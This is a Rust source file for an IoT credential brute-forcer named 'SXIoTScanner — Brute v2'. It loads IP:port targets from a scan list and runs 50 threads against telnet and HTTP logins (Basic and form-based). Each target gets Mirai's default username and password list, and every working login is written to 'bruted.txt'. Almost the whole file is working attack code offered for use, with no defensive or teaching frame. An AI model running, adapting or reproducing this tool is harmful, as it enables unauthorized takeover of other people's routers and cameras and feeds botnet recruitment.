use std::fs::{File, OpenOptions};
use std::io::{BufRead, BufReader, Read, Write};
use std::net::{SocketAddr, TcpStream};
use std::path::PathBuf;
use std::str::FromStr;
use std::sync::{Arc, Mutex};
use std::sync::atomic::{AtomicUsize, Ordering};
use std::time::Duration;
use std::thread;
use std::collections::VecDeque;

fn mirai_credentials() -> Vec<(&'static str, &'static str)> {
    vec![
        ("root",          "xc3511"),
        ("root",          "vizxv"),
        ("root",          "admin"),
        ("admin",         "admin"),
        ("root",          "888888"),
        ("root",          "xmhdipc"),
        ("root",          "default"),
        ("root",          "juantech"),
        ("root",          "123456"),
        ("root",          "54321"),
        ("support",       "support"),
        ("root",          ""),
        ("admin",         "password"),
        ("root",          "root"),
        ("root",          "12345"),
        ("user",          "user"),
        ("admin",         ""),
        ("root",          "pass"),
        ("admin",         "admin1234"),
        ("root",          "1111"),
        ("admin",         "smcadmin"),
        ("admin",         "1111"),
        ("root",          "666666"),
        ("root",          "password"),
        ("root",          "1234"),
        ("root",          "klv123"),
        ("Administrator", "admin"),
        ("service",       "service"),
        ("supervisor",    "supervisor"),
        ("guest",         "guest"),
        ("guest",         "12345"),
        ("guest",         ""),
        ("admin1",        "password"),
        ("administrator", "1234"),
        ("666666",        "666666"),
        ("888888",        "888888"),
        ("ubnt",          "ubnt"),
        ("root",          "klv1234"),
        ("root",          "Zte521"),
        ("root",          "hi3518"),
        ("root",          "jvbzd"),
        ("root",          "anko"),
        ("root",          "zlxx."),
        ("root",          "7ujMko0vizxv"),
        ("root",          "7ujMko0admin"),
        ("root",          "system"),
        ("root",          "ikwb"),
        ("root",          "dreambox"),
        ("root",          "user"),
        ("root",          "realtek"),
        ("root",          "00000000"),
        ("admin",         "1111111"),
        ("admin",         "1234"),
        ("admin",         "12345"),
        ("admin",         "54321"),
        ("admin",         "123456"),
        ("admin",         "7ujMko0admin"),
        ("admin",         "1234567890"),
        ("admin",         "pass"),
        ("admin",         "meinsm"),
        ("tech",          "tech"),
        ("mother",        "fucker"),
    ]
}

const IAC:  u8 = 0xFF;
const DONT: u8 = 0xFE;
const DO:   u8 = 0xFD;
const WONT: u8 = 0xFC;
const WILL: u8 = 0xFB;

fn strip_iac(stream: &mut TcpStream, raw: &[u8]) -> Vec<u8> {
    let mut out  = Vec::new();
    let mut i    = 0;
    while i < raw.len() {
        if raw[i] == IAC && i + 2 < raw.len() {
            let cmd    = raw[i + 1];
            let option = raw[i + 2];
            
            let reply = match cmd {
                DO   => Some([IAC, WONT, option]),
                WILL => Some([IAC, DONT, option]),
                _    => None,
            };
            if let Some(r) = reply {
                let _ = stream.write_all(&r);
            }
            i += 3;
        } else {
            out.push(raw[i]);
            i += 1;
        }
    }
    out
}

fn read_until(stream: &mut TcpStream, patterns: &[&str], timeout_ms: u64)
    -> Option<String>
{
    let _ = stream.set_read_timeout(Some(Duration::from_millis(timeout_ms)));
    let mut buf    = Vec::new();
    let mut tmp    = [0u8; 256];
    let deadline   = std::time::Instant::now() + Duration::from_millis(timeout_ms);

    loop {
        if std::time::Instant::now() > deadline { break; }
        match stream.read(&mut tmp) {
            Ok(0)  => break,
            Ok(n)  => {
                let clean = strip_iac(stream, &tmp[..n]);
                buf.extend_from_slice(&clean);
                let text = String::from_utf8_lossy(&buf).to_lowercase();
                for p in patterns {
                    if text.contains(p) { return Some(text); }
                }
            }
            Err(_) => break,
        }
    }
    if buf.is_empty() { None }
    else { Some(String::from_utf8_lossy(&buf).to_lowercase()) }
}

#[derive(Debug, PartialEq)]
enum TelnetResult {
    Success,
    WrongCreds,
    NoPrompt,
    ConnFailed,
}

fn telnet_try(ip: &str, port: u16, user: &str, pass: &str, timeout_ms: u64)
    -> TelnetResult
{
    let addr = match SocketAddr::from_str(&format!("{}:{}", ip, port)) {
        Ok(a)  => a,
        Err(_) => return TelnetResult::ConnFailed,
    };
    let mut stream = match TcpStream::connect_timeout(&addr, Duration::from_millis(timeout_ms)) {
        Ok(s)  => s,
        Err(_) => return TelnetResult::ConnFailed,
    };
    let _ = stream.set_write_timeout(Some(Duration::from_millis(timeout_ms)));

    
    let login_prompts  = &["login:", "username:", "user:", "user name:"];
    let pass_prompts   = &["password:", "passcode:"];
    let all_prompts: Vec<&str> = login_prompts.iter()
        .chain(pass_prompts.iter()).copied().collect();

    let banner = match read_until(&mut stream, &all_prompts, timeout_ms) {
        Some(b) => b,
        None    => return TelnetResult::NoPrompt,
    };

    
    let at_pass = pass_prompts.iter().any(|p| banner.contains(p)) &&
                  !login_prompts.iter().any(|p| banner.contains(p));

    
    if !at_pass {
        let _ = stream.write_all(format!("{}\r\n", user).as_bytes());

        
        let resp = read_until(&mut stream, pass_prompts, timeout_ms * 2);
        if resp.is_none() {
            return TelnetResult::WrongCreds;
        }
    }

    
    let _ = stream.write_all(format!("{}\r\n", pass).as_bytes());

    
    
    let shell_prompts  = ["# ", "$ ", "> ", "#\t", "$\t", "busybox",
                          "/ #", "/# ", "~ #", "~$ ", "~ $"];
    let fail_strings   = ["incorrect", "failed", "invalid", "denied",
                          "bad password", "authentication failed",
                          "login failed", "access denied", "wrong",
                          "error", "login:", "username:"]; 

    
    thread::sleep(Duration::from_millis(300));

    let all_post: Vec<&str> = shell_prompts.iter()
        .chain(fail_strings.iter()).copied().collect();

    let post = match read_until(&mut stream, &all_post, timeout_ms * 2) {
        Some(r) => r,
        
        None    => return TelnetResult::WrongCreds,
    };

    
    for f in &fail_strings {
        if post.contains(f) { return TelnetResult::WrongCreds; }
    }

    
    for s in &shell_prompts {
        if post.contains(s) { return TelnetResult::Success; }
    }

    
    let _ = stream.write_all(b"sh\r\n");
    thread::sleep(Duration::from_millis(200));
    let verify = read_until(&mut stream, &["#", "$", ">"], timeout_ms);
    match verify {
        Some(v) if v.contains('#') || v.contains('$') => TelnetResult::Success,
        _ => TelnetResult::WrongCreds,
    }
}

fn base64_encode(input: &str) -> String {
    const C: &[u8] = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
    let b = input.as_bytes();
    let mut o = String::new();
    let mut i = 0;
    while i < b.len() {
        let b0 = b[i] as u32;
        let b1 = if i+1 < b.len() { b[i+1] as u32 } else { 0 };
        let b2 = if i+2 < b.len() { b[i+2] as u32 } else { 0 };
        let n  = (b0 << 16) | (b1 << 8) | b2;
        o.push(C[((n >> 18) & 63) as usize] as char);
        o.push(C[((n >> 12) & 63) as usize] as char);
        o.push(if i+1 < b.len() { C[((n >> 6) & 63) as usize] as char } else { '=' });
        o.push(if i+2 < b.len() { C[(n & 63) as usize] as char }         else { '=' });
        i += 3;
    }
    o
}

fn http_send_recv(stream: &mut TcpStream, req: &str, timeout_ms: u64) -> Option<String> {
    let _ = stream.set_read_timeout(Some(Duration::from_millis(timeout_ms)));
    let _ = stream.set_write_timeout(Some(Duration::from_millis(timeout_ms)));
    stream.write_all(req.as_bytes()).ok()?;

    let mut buf = Vec::new();
    let mut tmp = [0u8; 4096];
    let deadline = std::time::Instant::now() + Duration::from_millis(timeout_ms);
    loop {
        if std::time::Instant::now() > deadline { break; }
        match stream.read(&mut tmp) {
            Ok(0)  => break,
            Ok(n)  => { buf.extend_from_slice(&tmp[..n]); }
            Err(_) => break,
        }
    }
    Some(String::from_utf8_lossy(&buf).to_string())
}

#[derive(Debug, PartialEq)]
enum AuthType {
    BasicAuth,
    FormBased { action: String, user_field: String, pass_field: String },
    Unknown,
}

fn detect_auth(ip: &str, port: u16, timeout_ms: u64) -> AuthType {
    let addr = match SocketAddr::from_str(&format!("{}:{}", ip, port)) {
        Ok(a)  => a,
        Err(_) => return AuthType::Unknown,
    };
    let mut stream = match TcpStream::connect_timeout(&addr, Duration::from_millis(timeout_ms)) {
        Ok(s)  => s,
        Err(_) => return AuthType::Unknown,
    };

    let req = format!(
        "GET / HTTP/1.0\r\nHost: {}:{}\r\nConnection: close\r\n\r\n",
        ip, port
    );
    let resp = match http_send_recv(&mut stream, &req, timeout_ms) {
        Some(r) => r,
        None    => return AuthType::Unknown,
    };

    
    if resp.contains("401") && resp.to_lowercase().contains("www-authenticate: basic") {
        return AuthType::BasicAuth;
    }

    
    let lower = resp.to_lowercase();
    if lower.contains("<form") && lower.contains("password") {
        
        let action = extract_attr(&lower, "action").unwrap_or_else(|| "/".to_string());
        
        let user_field = detect_field(&lower, &["username", "user", "login", "name", "loginname"])
            .unwrap_or_else(|| "username".to_string());
        let pass_field = detect_field(&lower, &["password", "pass", "passwd", "pwd"])
            .unwrap_or_else(|| "password".to_string());
        return AuthType::FormBased { action, user_field, pass_field };
    }

    
    AuthType::Unknown
}

fn extract_attr(html: &str, attr: &str) -> Option<String> {
    let needle = format!("{}=\"", attr);
    let start  = html.find(&needle)? + needle.len();
    let end    = html[start..].find('"')? + start;
    Some(html[start..end].to_string())
}

fn detect_field(html: &str, candidates: &[&str]) -> Option<String> {
    for c in candidates {
        let patterns = [
            format!("name=\"{}\"", c),
            format!("name='{}'",  c),
            format!("name={}",    c),
        ];
        for p in &patterns {
            if html.contains(p.as_str()) {
                return Some(c.to_string());
            }
        }
    }
    None
}

#[derive(Debug, PartialEq)]
enum HttpResult { Success, WrongCreds, ConnFailed }

fn http_basic_try(ip: &str, port: u16, user: &str, pass: &str, timeout_ms: u64)
    -> HttpResult
{
    let addr = match SocketAddr::from_str(&format!("{}:{}", ip, port)) {
        Ok(a)  => a,
        Err(_) => return HttpResult::ConnFailed,
    };
    let mut stream = match TcpStream::connect_timeout(&addr, Duration::from_millis(timeout_ms)) {
        Ok(s)  => s,
        Err(_) => return HttpResult::ConnFailed,
    };

    let creds = base64_encode(&format!("{}:{}", user, pass));
    let req = format!(
        "GET / HTTP/1.0\r\nHost: {}:{}\r\nAuthorization: Basic {}\r\nConnection: close\r\n\r\n",
        ip, port, creds
    );
    let resp = match http_send_recv(&mut stream, &req, timeout_ms) {
        Some(r) => r,
        None    => return HttpResult::ConnFailed,
    };

    let status_line = resp.lines().next().unwrap_or("").to_lowercase();

    
    if status_line.contains("200") { return HttpResult::Success; }
    
    if status_line.contains("401") { return HttpResult::WrongCreds; }
    
    if status_line.contains("302") || status_line.contains("301") {
        
        let lower = resp.to_lowercase();
        if lower.contains("location:") {
            let loc = lower.lines()
                .find(|l| l.starts_with("location:"))
                .unwrap_or("");
            if loc.contains("login") || loc.contains("signin") {
                return HttpResult::WrongCreds;
            }
            return HttpResult::Success; 
        }
    }

    HttpResult::WrongCreds
}

fn http_form_try(
    ip: &str, port: u16,
    user: &str, pass: &str,
    action: &str, user_field: &str, pass_field: &str,
    timeout_ms: u64,
) -> HttpResult {
    let addr = match SocketAddr::from_str(&format!("{}:{}", ip, port)) {
        Ok(a)  => a,
        Err(_) => return HttpResult::ConnFailed,
    };
    let mut stream = match TcpStream::connect_timeout(&addr, Duration::from_millis(timeout_ms)) {
        Ok(s)  => s,
        Err(_) => return HttpResult::ConnFailed,
    };

    let body = format!("{}={}&{}={}", user_field, user, pass_field, pass);
    let req  = format!(
        "POST {} HTTP/1.0\r\n\
         Host: {}:{}\r\n\
         Content-Type: application/x-www-form-urlencoded\r\n\
         Content-Length: {}\r\n\
         Connection: close\r\n\r\n{}",
        action, ip, port, body.len(), body
    );

    let resp = match http_send_recv(&mut stream, &req, timeout_ms) {
        Some(r) => r,
        None    => return HttpResult::ConnFailed,
    };

    let lower       = resp.to_lowercase();
    let status_line = resp.lines().next().unwrap_or("").to_lowercase();

    
    let fail_body = ["invalid", "incorrect", "wrong", "failed",
                     "error", "unauthorized", "denied", "bad credentials"];
    for f in &fail_body {
        if lower.contains(f) { return HttpResult::WrongCreds; }
    }

    
    if status_line.contains("200") {
        
        let ok_body = ["logout", "dashboard", "welcome", "home", "main",
                       "setting", "config", "status", "overview", "system"];
        for s in &ok_body {
            if lower.contains(s) { return HttpResult::Success; }
        }
        
        return HttpResult::WrongCreds;
    }

    
    if status_line.contains("302") || status_line.contains("301") {
        if lower.contains("location:") {
            let loc = lower.lines()
                .find(|l| l.starts_with("location:"))
                .unwrap_or("");
            if loc.contains("login") || loc.contains("signin") || loc.contains("auth") {
                return HttpResult::WrongCreds;
            }
            return HttpResult::Success;
        }
    }

    HttpResult::WrongCreds
}

#[derive(Clone)]
struct Target {
    ip:   String,
    port: u16,
}

fn parse_targets(path: &PathBuf) -> Vec<Target> {
    let file   = File::open(path).expect("Cannot open brute input file");
    let reader = BufReader::new(file);
    let mut targets = Vec::new();
    for line in reader.lines().flatten() {
        let line = line.trim().to_string();
        if line.is_empty() { continue; }
        if let Some((ip, port_str)) = line.rsplit_once(':') {
            if let Ok(port) = port_str.parse::<u16>() {
                targets.push(Target { ip: ip.to_string(), port });
            }
        }
    }
    targets
}

fn is_telnet_port(p: u16) -> bool {
    matches!(p, 23 | 2323 | 7547 | 48101 | 23231 | 7574)
}
fn is_http_port(p: u16) -> bool {
    matches!(p, 80|81|82|83|84|85|8000|8008|8080|8081|8082|8083|
                8085|8086|8088|8090|8181|8443|8888|9000|9090|9999|443|4443)
}

fn main() {
    let args: Vec<String> = std::env::args().collect();
    let mut brt_file   = PathBuf::from("scanneds.txt");
    let mut out_file   = PathBuf::from("bruted.txt");
    let mut workers    = 50usize;
    let mut timeout_ms = 3000u64;

    let mut i = 1;
    while i < args.len() {
        match args[i].as_str() {
            "--brt"     => { i += 1; brt_file   = PathBuf::from(&args[i]); }
            "-out"      => { i += 1; out_file   = PathBuf::from(&args[i]); }
            "--workers" => { i += 1; workers    = args[i].parse().unwrap_or(50); }
            "--timeout" => { i += 1; timeout_ms = args[i].parse().unwrap_or(3000); }
            _ => {}
        }
        i += 1;
    }

    println!("╔══════════════════════════════════════════╗");
    println!("║   SXIoTScanner — Brute v2 (fixed)        ║");
    println!("╚══════════════════════════════════════════╝");
    println!("  Input  : {}", brt_file.display());
    println!("  Output : {}", out_file.display());
    println!("  Workers: {}", workers);
    println!("  Timeout: {}ms\n", timeout_ms);

    let targets     = parse_targets(&brt_file);
    let total       = targets.len();
    let creds       = Arc::new(mirai_credentials());
    let queue: Arc<Mutex<VecDeque<Target>>> = Arc::new(Mutex::new(targets.into()));

    println!("  Targets  : {}", total);
    println!("  Cred sets: {}\n", creds.len());

    let out     = Arc::new(Mutex::new(
        OpenOptions::new()
            .write(true).create(true).truncate(true)
            .open(&out_file).expect("Cannot open output"),
    ));
    let counter = Arc::new(AtomicUsize::new(0));
    let hits    = Arc::new(AtomicUsize::new(0));
    let mut handles = Vec::new();

    for _ in 0..workers {
        let queue   = Arc::clone(&queue);
        let creds   = Arc::clone(&creds);
        let out     = Arc::clone(&out);
        let counter = Arc::clone(&counter);
        let hits    = Arc::clone(&hits);

        let handle = thread::spawn(move || {
            loop {
                
                let t = {
                    let mut q = queue.lock().unwrap();
                    q.pop_front()
                };
                let t = match t { Some(x) => x, None => break };

                
                let auth_type = if is_http_port(t.port) {
                    detect_auth(&t.ip, t.port, timeout_ms)
                } else {
                    AuthType::Unknown
                };

                for &(user, pass) in creds.iter() {
                    let success = if is_telnet_port(t.port) {
                        telnet_try(&t.ip, t.port, user, pass, timeout_ms)
                            == TelnetResult::Success
                    } else if is_http_port(t.port) {
                        match &auth_type {
                            AuthType::BasicAuth => {
                                http_basic_try(&t.ip, t.port, user, pass, timeout_ms)
                                    == HttpResult::Success
                            }
                            AuthType::FormBased { action, user_field, pass_field } => {
                                http_form_try(
                                    &t.ip, t.port, user, pass,
                                    action, user_field, pass_field,
                                    timeout_ms,
                                ) == HttpResult::Success
                            }
                            AuthType::Unknown => {
                                
                                http_basic_try(&t.ip, t.port, user, pass, timeout_ms)
                                    == HttpResult::Success
                            }
                        }
                    } else {
                        
                        telnet_try(&t.ip, t.port, user, pass, timeout_ms)
                            == TelnetResult::Success
                    };

                    if success {
                        let line = format!("{}:{}:{}:{}\n", t.ip, t.port, user, pass);
                        println!("  [+] {}", line.trim());
                        let mut f = out.lock().unwrap();
                        let _ = f.write_all(line.as_bytes());
                        let _ = f.flush();
                        hits.fetch_add(1, Ordering::Relaxed);
                        break; 
                    }
                }

                let done = counter.fetch_add(1, Ordering::Relaxed) + 1;
                if done % 100 == 0 {
                    println!("  [~] {}/{} | hits: {}",
                        done, total, hits.load(Ordering::Relaxed));
                }
            }
        });
        handles.push(handle);
    }

    for h in handles { h.join().unwrap(); }
    println!("\n  [✓] Done — hits: {} — {}",
        hits.load(Ordering::Relaxed), out_file.display());
}
